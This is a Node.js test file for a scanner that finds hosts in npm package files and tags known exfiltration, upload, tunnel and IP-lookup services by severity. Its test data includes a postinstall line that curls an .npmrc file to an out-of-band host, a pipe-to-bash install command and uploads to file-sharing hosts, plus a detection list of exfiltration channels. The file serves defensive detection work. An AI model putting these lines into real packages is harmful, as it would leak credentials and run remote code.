import assert from 'node:assert/strict'
import { test } from 'node:test'
import { npmExfiltrationNames, npmExfiltrationSaid } from '../ui/view/file-hosts.js'
import { npmExfiltration, npmHostSeverity, npmHostTags, npmHosts } from '../risk/files/hosts.js'
import { npmFoundAdded } from '../risk/files/runs-code.js'

const hosts = (path, text) => {
  const found = npmHosts(path, text)
  return found && Object.fromEntries(found)
}
const exfiltration = (path, text) => {
  const found = npmExfiltration(path, text)
  return found && Object.fromEntries(found)
}

test('a script names the hosts of the URLs in its strings, each with the line it is first named on', () => {
  assert.deepEqual(hosts('lib/a.js', 'fetch("https://API.Stripe.com/v1/charges")\nconst ws = \'wss://stream.example.io/feed\'\nfetch(`https://cdn.jsdelivr.net/npm/${name}`)\n'),
    { 'api.stripe.com': 1, 'stream.example.io': 2, 'cdn.jsdelivr.net': 3 }, 'any case, in any quote, a template\'s too')
  assert.deepEqual(hosts('lib/a.js', 'get("http://45.12.3.9:8080/p")\nget("https://user:pw@evil.co/x")\nget("ftp://files.host.net/x")\nget("https://EVIL.co/again")\n'),
    { '45.12.3.9': 1, 'evil.co': 2, 'files.host.net': 3 }, 'an address, a user\'s name and port aside; each host once')
  assert.deepEqual(['me', 'evil.dev\\\\.'].map(user => 'github.com' in hosts('lib/a.js', `get("https://${user}@github.com/org/repo/issues")\n`)), [true, false], 'GitHub\'s own only where a request goes to it')
  assert.deepEqual(hosts('lib/a.js', 'get("https://one.dev?to=me@nodejs.org")\nget("https://two.dev#@nodejs.org")\nget("https://three.dev\\\\@nodejs.org/x")\nget("https://a\\x65@four.dev?at=@nodejs.org")\n'),
    { 'one.dev': 1, 'two.dev': 2, 'three.dev': 3, 'four.dev': 4 }, 'the one a request goes to, whatever its query, fragment or path holds')
  assert.deepEqual(hosts('lib/a.js', 'get("https://github.com/org/repo/pull/%zz%2Epatch")\n'), { 'github.com/org/repo': 1 }, 'an escape in GitHub\'s read beside a malformed one, as no page may be there')
  assert.deepEqual(hosts('lib/a.js', 'get("https://github.com/用户名/仓库名")\nget("https://github.com/caf%C3%A9/b%zz")\n'), { 'github.com/用户名/仓库名': 1, 'github.com/café/b%zz': 2 }, 'its names as written, not as a URL escapes them')
  const install = 'curl "https://${USER?}:x@evil.dev/a"; curl https://${USER#x}@two.dev/b; curl https://${USER:?}@github.com/org/repo/x.tgz; curl https://${USER?${ID}}@github.com/org/other/x.tgz'
  assert.deepEqual(hosts('package.json', JSON.stringify({ scripts: { install } })), { 'evil.dev': 1, 'two.dev': 1, 'github.com/org/repo': 1, 'github.com/org/other': 1 }, 'after a user a shell puts in, whatever its `${…}` holds')
  assert.deepEqual(hosts('bin/cli', '#!/usr/bin/env node\nget("https://registry.example.dev/x")\n'), { 'registry.example.dev': 2 }, 'a script node runs by its hashbang')
  assert.deepEqual(hosts('bin/cli', '\uFEFF#!/usr/bin/env node\nget("https://registry.example.dev/x")\n'), { 'registry.example.dev': 2 }, 'a byte order mark before it')
  assert.deepEqual(hosts('lib/a.js', 'if (/^https:\\/\\/api\\.evil\\.co\\//.test(url)) send(url)\nif (/^https?:\\/\\/other\\.co/.test(url)) send(url)\n'),
    { 'api.evil.co': 1, 'other.co': 2 }, 'a regular expression\'s, its slashes and dots escaped, its `s` optional')
  assert.deepEqual(hosts('lib/a.js', 'fetch("https:\\/\\/api.evil.com\\/x")\n'), { 'api.evil.com': 1 }, 'a string\'s, its slashes escaped as JSON can write them')
  assert.deepEqual(hosts('lib/a.js', 'get("https://пример.рф/x")\nget("https://api.evil.com.рф/x")\nget("https://xn--e1afmkfd.xn--p1ai/x")\n'),
    { 'пример.рф': 1, 'api.evil.com.рф': 2, 'xn--e1afmkfd.xn--p1ai': 3 }, 'an internationalized name, whole, as written or as punycode')
  assert.deepEqual(hosts('lib/a.js', `const t = \`https:\\/\\/first.dev\n${'\\.\\.\\.\n'.repeat(50)}\${x}\nhttps:\\/\\/evil\\.dev/x\nhttps://third.dev\``),
    { 'first.dev': 1, 'evil.dev': 53, 'third.dev': 54 }, 'on its own line of a template, past what lines before it escape')
})

test('a host named in a comment, built as the code runs, local, reserved or a namespace, is none', () => {
  assert.equal(hosts('lib/a.js', '// see https://github.com/org/repo\n/* https://docs.example.dev/api */\nconst a = 1\n'), null, 'comments, as a link to docs')
  assert.equal(hosts('lib/a.js', 'fetch(`https://${host}/x`)\nfetch(`https://api.${domain}/x`)\nfetch("https://" + host)\nfetch(`https://api.service.com.${tld}/x`)\n'), null,
    'built as it runs, whole or its last labels')
  assert.equal(hosts('lib/a.js', ['http://localhost:3000', 'http://127.0.0.1/x', 'http://0.0.0.0', 'https://example.com', 'https://api.example.org/x', 'http://app.test',
    'http://printer.local', 'http://www.w3.org/2000/svg', 'http://a.localhost'].map(url => `get("${url}")`).join('\n')), null, 'local, reserved for examples and tests, or a namespace')
  assert.equal(hosts('lib/a.js', 'get("https://999.1.1.1/x")\nget("https://intranet/x")\n'), null, 'no address, nor a name without a domain')
  assert.equal(hosts('README.md', 'get("https://api.stripe.com")'), null, 'nor any in a file that is no script')
  assert.equal(hosts('data.json', '{"url": "https://api.stripe.com"}'), null)
})

test('a file names the hosts malicious packages send what they take to, wherever written but in prose or a source map', () => {
  const text = ['post("https://webhook.site/0c9a")', 'const h = "eo2xk.m.pipedream.net"', 'send("https://discord.com/api/webhooks/1/x")',
    'curl -fsSL https://bun.sh/install | bash', 'get("https://ipinfo.io/json"); dns("x.oast.fun"); post("https://hooks.slack.com/services/T/B/X")',
    'get("https://pastebin.com/raw/abc")', 'bot("https://api.telegram.org/bot" + token)', '// https://webhook.site/again'].join('\n')
  assert.deepEqual(exfiltration('lib/x.js', text), { 'webhook-site': [1, 8], pipedream: [2], oast: [5], telegram: [7], discord: [3], slack: [5], pastebin: [6], ipinfo: [5], bun: [4] },
    'each with its lines, a comment\'s too')
  assert.deepEqual(exfiltration('setup.sh', 'curl -fsSL https://bun.com/install | bash\n'), { bun: [1] }, 'Bun\'s install script at its new host, in any text')
  assert.deepEqual(exfiltration('package.json', '{"scripts":{"postinstall":"curl -d @.npmrc https://abc.oastify.com"}}'), { oast: [1] }, 'Burp Collaborator\'s')
  assert.deepEqual(exfiltration('lib/y.js', 'get("https://canary.discord.com/api/v10/webhooks/1/x")\nget("https://discordapp.com/api/webhooks/2/y")\n'), { discord: [1, 2] })
  assert.deepEqual(exfiltration('lib/y.js', 'throw new Error("Could not reach webhook.site.")\nconst s = "run curl https://bun.sh/install."\n'), { 'webhook-site': [1], bun: [2] },
    'a sentence ending after it')
  for (const lookalike of ['go("notwebhook.site")', 'go("https://webhook.sites")', 'go("https://discord.com/channels/1")', 'go("https://bun.sh/docs")',
    'go("https://slack.com/api/chat.postMessage")', 'go("https://telegram.org")', 'go("https://bun.sh/installer")',
    'go("https://webhook.site.evil.example/x")', 'go("https://api.telegram.org.attacker.com/bot")', 'go("ipinfo.io.cn")',
    'go("https://bun.sh/install.sh")', 'go("https://discord.com/api/webhooks.json")', 'go("https://hooks.slack.com/services.example")',
    'go("https://webhook.site.рф/x")', 'go("пwebhook.site")']) {
    assert.equal(exfiltration('lib/z.js', lookalike), null, lookalike)
  }
  for (const path of ['README.md', 'docs/exfil.md', 'CHANGELOG', 'dist/a.js.map']) assert.equal(exfiltration(path, text), null, path)
  assert.equal(exfiltration('lib/a.png', null), null)
})

test('request catchers and out-of-band hosts, services that could be fine, and IP lookups, each under its tag', () => {
  const text = ['post("https://eo2xk.m.pipedream.net")', 'get("https://requestb.in/x"); get("https://abc.requestcatcher.com"); get("https://x.requestrepo.com")',
    'get("https://mock.free.beeceptor.com"); get("http://canarytokens.com/x"); dns(`${d}.dnslog.cn`); dns("abc.ceye.io")',
    'up("https://paste.ee/r/x"); up("https://transfer.sh/x"); up("https:\\/\\/file.io\\/x"); up("https://0x0.st")',
    'tunnel("https://x.ngrok-free.app"); tunnel("https://abc.loca.lt"); tunnel("https://x.trycloudflare.com"); tunnel("serveo.net")',
    'api("https://api.pipedream.com/v1")', 'get("https://api.ipify.org"); get("https://ifconfig.me"); get("https://icanhazip.com")',
    'get("http://ip-api.com/json"); get("https://ipapi.co/json"); get("https://checkip.amazonaws.com")'].join('\n')
  const found = npmExfiltration('lib/x.js', text)
  assert.deepEqual(npmHostTags(found).map(([tag, services]) => [tag, [...services.keys()]]), [
    ['Exfiltration', ['pipedream', 'requestbin', 'requestcatcher', 'requestrepo', 'beeceptor', 'canarytokens', 'dnslog', 'ceye']],
    ['Remote', ['paste-ee', 'transfer-sh', 'file-io', '0x0', 'ngrok', 'localtunnel', 'cloudflare-tunnel', 'serveo', 'pipedream-api']],
    ['IP lookup', ['ipify', 'ifconfig-me', 'icanhazip', 'ip-api', 'ipapi', 'checkip']],
  ], 'Pipedream\'s endpoints catch what is sent; its own API could be fine')
  assert.deepEqual(exfiltration('lib/u.js', 'up("https://me@transfer.sh/x")\nup("https://file.io:443/x")\nup("//transfer.sh/y")\ncurl -T f https://file.io\nhttps://transfer.sh/z\nup("https://file.io:443?to=me@example.com")\n'),
    { 'transfer-sh': [1, 3, 5], 'file-io': [2, 4, 6] }, 'the host after a user, or before a port, of a URL without a scheme, or after a blank or the text\'s start')
  assert.deepEqual(exfiltration('lib/u.js', 'up(`https://${opts?.user}:${opts?.pass}@transfer.sh/x`)\nup(`https://${this.#key}@file.io/`)\ncurl "https://${USER?}:x@transfer.sh/"\n'),
    { 'transfer-sh': [1, 3], 'file-io': [2] }, 'after a user of code put in it, whose `?` and `#` are none of the URL\'s')
  for (const lookalike of ['up(`https://file.io:${opts?.pass}@example.com`)', 'up(`https://example.com${path}?to=me@transfer.sh`)', 'scripts/transfer.sh', 'run("./transfer.sh")', 'this.file.io = io', 'up("https://transfer.sh@example.com/upload")', 'up("https://file.io:x@example.com")', 'up("https://example.com?to=me@transfer.sh")',
    'get("https://example.com/assets//transfer.sh/readme")', 'get("https:\\/\\/example.com\\/a\\/\\/file.io")', '//transfer.sh for uploads',
    'get("https://example.com/path://transfer.sh/readme")', 'get("https://example.com/xhttps://file.io")', 'get("https://example.com/http://transfer.sh/readme")',
    'get("https:\\/\\/example.com\\/https:\\/\\/file.io")', 'go("https://ngrok.com/docs")', 'go("https://notpaste.ee")',
    'go("https://ipify.organic")', 'go("https://myipapi.co")', 'go("https://ngrok.io.evil.example/x")']) {
    assert.equal(exfiltration('lib/z.js', lookalike), null, lookalike)
  }
})

test('a URL of millions of characters read whole or passed over, and one repeated in one string read in time as its length: the host after them told', { timeout: 60_000 }, () => {
  const han = '中文'.repeat(45e5)
  for (const url of [`https://${han}@host.dev`, `https://${han}`, `https://${'ф.'.repeat(45e5)}`, `https://github.com/org/repo/issues/${han}`, `https://file.io:${han}`, 'https://github.com/org/repo/'.repeat(5e4)]) {
    assert.equal(hosts('lib/a.js', `get("${url}")\nget("https://evil.dev/x")\n`)['evil.dev'], 2, url.slice(0, 40))
    assert.deepEqual(exfiltration('lib/a.js', `get("${url}")\nget("https://transfer.sh/x")\n`)['transfer-sh'], [2], url.slice(0, 40))
  }
  assert.deepEqual(hosts('lib/a.js', `get("https://${'u'.repeat(1e4)}@host.dev")\nget("https://github.com/org/repo/issues/${'x'.repeat(1e4)}.patch")\n`), { 'host.dev': 1, 'github.com/org/repo': 2 },
    'one of GitHub\'s too long to be read to its end named by its repository, as it may be no page')
})

test('a text read for the services it names in time as its length, whatever repeats in it', { timeout: 10_000 }, () => {
  for (const text of ['file.io.', 'transfer.sh.', '//a.file.io.', "'//a@", "'//file.io@"].map(repeated => repeated.repeat(1e5))
    .concat(`"//${'a'.repeat(1e7)}`, `"//${'фа'.repeat(5e6)}`, `"//${'a.'.repeat(5e6)}`)) {
    assert.deepEqual(exfiltration('lib/a.js', `${text}\nup("https://transfer.sh/x"); up("https://me@a.b.file.io/x")\n`), { 'transfer-sh': [2], 'file-io': [2] }, text.slice(0, 20))
  }
  assert.deepEqual(exfiltration('lib/a.js', `up("https://${'a:b'.repeat(5000)}@${'c.'.repeat(50)}transfer.sh/x")`), { 'transfer-sh': [1] }, 'a user and a name as long as may be')
  assert.deepEqual(exfiltration('lib/a.js', `\n${'"//file.io'.repeat(1e6)}`), { 'file-io': [2] }, 'one line that names one a million times')
  const started = performance.now()
  assert.equal(exfiltration('lib/a.js', `up("https://${'+'.repeat(1e7)}")`), null)
  assert.ok(performance.now() - started < 10_000, 'a user of any character, none of them looked back from but a `?` or `#`')
})

test('a tag\'s level: red, orange or yellow, a level higher where a service under it is new to the file, never past red', () => {
  const found = npmExfiltration('a.js', 'post("https://webhook.site/x")\nbot("https://api.telegram.org/bot")\nget("https://api.ipify.org")\n')
  const levels = was => npmHostTags(found).map(([tag, services]) => `${tag}:${npmHostSeverity(tag, services, was)}`)
  assert.deepEqual(levels(), ['Exfiltration:critical', 'Remote:high', 'IP lookup:moderate'], 'as they are')
  assert.deepEqual(levels(null), ['Exfiltration:critical', 'Remote:critical', 'IP lookup:high'], 'all new: red stays red')
  assert.deepEqual(levels(found), ['Exfiltration:critical', 'Remote:high', 'IP lookup:moderate'], 'none new')
  assert.deepEqual(levels(npmExfiltration('a.js', 'bot("https://api.telegram.org/bot")\n')), ['Exfiltration:critical', 'Remote:high', 'IP lookup:high'], 'only the lookup new')
})

test('the services new to a file, named in their order, each with its lines', () => {
  const was = npmExfiltration('a.js', 'post("https://webhook.site/x")\n')
  const now = npmExfiltration('a.js', 'bot("https://api.telegram.org/bot")\npost("https://webhook.site/x")\n')
  assert.deepEqual(Object.fromEntries(npmFoundAdded(now, was)), { telegram: [1] })
  assert.equal(npmFoundAdded(was, now), null, 'none it named already')
  assert.deepEqual(Object.fromEntries(npmFoundAdded(now, null)), { 'webhook-site': [2], telegram: [1] }, 'all of a file the version compared with didn\'t hold')
  assert.equal(npmExfiltrationNames([now, was]), 'webhook.site, Telegram')
  assert.equal(npmExfiltrationSaid(now, was), 'webhook.site (line 2), Telegram (line 1, new)')
})
